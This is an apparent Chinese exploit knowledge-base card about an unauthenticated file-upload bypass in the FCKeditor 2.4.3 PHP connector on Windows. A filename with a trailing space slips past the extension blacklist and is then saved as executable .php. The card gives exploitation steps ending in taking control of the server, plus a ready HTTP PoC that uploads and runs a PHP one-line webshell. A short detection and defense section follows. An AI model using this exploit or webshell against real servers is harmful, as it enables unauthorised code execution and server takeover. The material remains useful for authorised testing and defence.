---
id: web-generic-file-upload-fckeditor-connector-trailing-space-php
title: FCKeditor 2.4.3 PHP 连接器默认黑名单：multipart 文件名尾随空格使后缀校验失配，Windows 落盘去空格还原 .php 执行
type: scenario
domain: web
path: web/generic/file-upload
technique: fckeditor-connector-denied-ext-trailing-space-windows
tags:
- web
- file-upload
- fckeditor
- php
- blacklist
- trailing-space
- windows
- webshell
affected_versions: 2.4.3
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:38:27+08:00'
  notes: 已对照原文全文与全部图片核对：2.4.3 默认 DeniedExtensions 黑名单、multipart filename 尾空格（05091707156.php 后带空格）使扩展名 php+空格不命中黑名单、Windows 落盘去空格、经 connectors/uploads/file/05091707156.php?kkk=phpinfo() 执行，与原文图40-44一致；affected_versions 2.4.3 为原文明确标注。Windows 为前提，Linux 上尾空格保留则该变体失效。
url: /docs/web/generic/file-upload/web-generic-file-upload-fckeditor-connector-trailing-space-php/
draft: false
kb_aliases:
- FCKeditor 2.4.3 任意文件上传
- FCKeditor upload.php
- 编辑器连接器上传
- 文件名尾空格绕过
- Windows 落盘去空格
- fckeditor connector webshell
---

## 一句话结论

FCKeditor 2.4.3 的 PHP 文件管理器连接器使用默认后缀黑名单（含 `php/php2/php3/php4/php5/phtml/asp/aspx/jsp` 等），在 Windows 上把 multipart 文件名写成 `shell.php `（尾随一个空格），连接器取最后一个点后的扩展名得到 `php `、与黑名单精确比较不命中而放行；`move_uploaded_file` 落盘时 Win32 去掉文件名尾部空格，实际保存为 `shell.php`，访问连接器的 uploads 目录即执行。

## 原理

- **连接器与默认黑名单**：FCKeditor 2.4.3 自带 PHP connector（`/fckeditor/editor/filemanager/browser/default/connectors/php/connector.php`），其 `config.php` 用 `$Config['DeniedExtensions']` 数组限制上传后缀，默认列表包含 `html,htm,php,php2,php3,php4,php5,phtml,pwml,inc,asp,aspx,ascx,jsp,cfm,cfc,pl,bat,exe,com,dll,vbs,js,reg,cgi,htaccess,asis,sh,shtml,shtm,phtm`。
- **后缀比较未规范化**：连接器从文件名中取最后一个 `.` 之后的部分作为扩展名，与黑名单数组做精确比较；`shell.php ` 的扩展名是 `php `（带尾空格），与数组中的 `php` 不相等，校验通过。黑名单、比较前均未 `trim`/规范化。
- **Windows 落盘规范化**：Win32 文件 API 创建文件时会去掉路径组件末尾的空格与点，`move_uploaded_file()` 以 `shell.php ` 为目标名时实际生成 `shell.php`，出现「校验看到的名字 ≠ 磁盘上的名字」。
- **可访问与解析**：上传目录由 `$Config['UserFilesPath']` 指定（原文改为 `/fckeditor/editor/filemanager/browser/default/connectors/uploads/`），位于 Web 根内；响应 `OnUploadCompleted` 回显带尾空格的文件名，去掉空格访问 `.php` 即由 Apache + PHP 解析执行（原文环境 Windows phpStudy，Apache 2.4.18、PHP 5.2.17）。
- **无认证**：该连接器默认不校验登录态，知道 test.html/connector.php 路径即可直接发包上传。

## 触发条件

- 目标使用 FCKeditor 2.4.3（或同代默认配置的 PHP connector），`connector.php` 可未授权访问。
- PHP 运行在 Windows 主机（文件系统去掉尾空格）；Linux 上尾空格保留，该变体失效。
- `UserFilesPath` 指向 Web 可访问目录且允许 PHP 解析。
- 连接器的 `DeniedExtensions` 为默认黑名单、比较前未做规范化。

## 利用步骤

1. 访问 `/fckeditor/editor/filemanager/browser/default/connectors/test.html`（或直接请求 `connector.php?Command=GetFoldersAndFiles&Type=File&CurrentFolder=/`）确认连接器可用及上传目录。
2. 在连接器页面选择一张正常 JPG 上传并抓包，确认 `Command=FileUpload&Type=File&CurrentFolder=/` 的 multipart 结构。
3. 把 `filename` 改为 `xxx.php `（末尾保留一个空格），内容为 PHP 代码，`Content-Type` 保持 `image/jpeg`，发送。
4. 响应返回 `OnUploadCompleted(0,"xxx.php ")`；访问 `.../connectors/uploads/file/xxx.php?kkk=phpinfo()`（URL 中不带空格）确认执行。
5. 换成一句话木马并连接获取服务器权限。

## PoC

```http
POST /fckeditor/editor/filemanager/browser/default/connectors/php/connector.php?Command=FileUpload&Type=File&CurrentFolder=/ HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="NewFile"; filename="05091707156.php "
Content-Type: image/jpeg

<?php assert($_REQUEST["kkk"]);?>
------X--
```

```text
# 访问（文件名尾空格已被 Windows 去掉）
GET /fckeditor/editor/filemanager/browser/default/connectors/uploads/file/05091707156.php?kkk=phpinfo()
```

## 变体与关联

- **同机制通用卡**：[[web-generic-file-upload-save-name-pathinfo-trailing-space]]（save_name 尾空格 + pathinfo 黑名单）、[[web-generic-file-upload-extension-blacklist-trailing-space]]（Java Servlet 尾空格变体）——本卡是 FCKeditor connector 这一产品路径上的实例。
- **同类「校验名≠落盘名」**：尾点、`::$DATA`（[[web-generic-file-upload-windows-ntfs-data-stream-extension-bypass]]）、大小写（[[web-generic-file-upload-uppercase-extension-blacklist-bypass]]）、双写（[[web-generic-file-upload-blacklist-double-write-bypass]]）。
- **无 Windows 前提**：连接器默认黑名单已漏 `php2/php3/php5/phtml/phtm` 等 Apache 可解析后缀，可直接用这些后缀上传（见 [[web-generic-file-upload-apache-alternate-php-extension]]）。
- **边界**：连接器被删除、配置改白名单、上传目录禁止脚本解析或服务器只映射 `.php` 时，本路径不成立。

## 检测与防御

- **检测**：multipart `filename` 出现尾随空格/点；连接器响应回显的文件名带空格；uploads 目录出现 `.php` 等脚本文件；对 `connector.php` 的上传请求做审计与告警。
- **防御**：删除未使用的 FCKeditor 连接器或限制访问；后缀校验改白名单并在比较前 `trim`、转小写、去除尾部点/空格；上传目录移出 Web 根或禁止脚本解析；升级/替换已停止维护的编辑器版本。
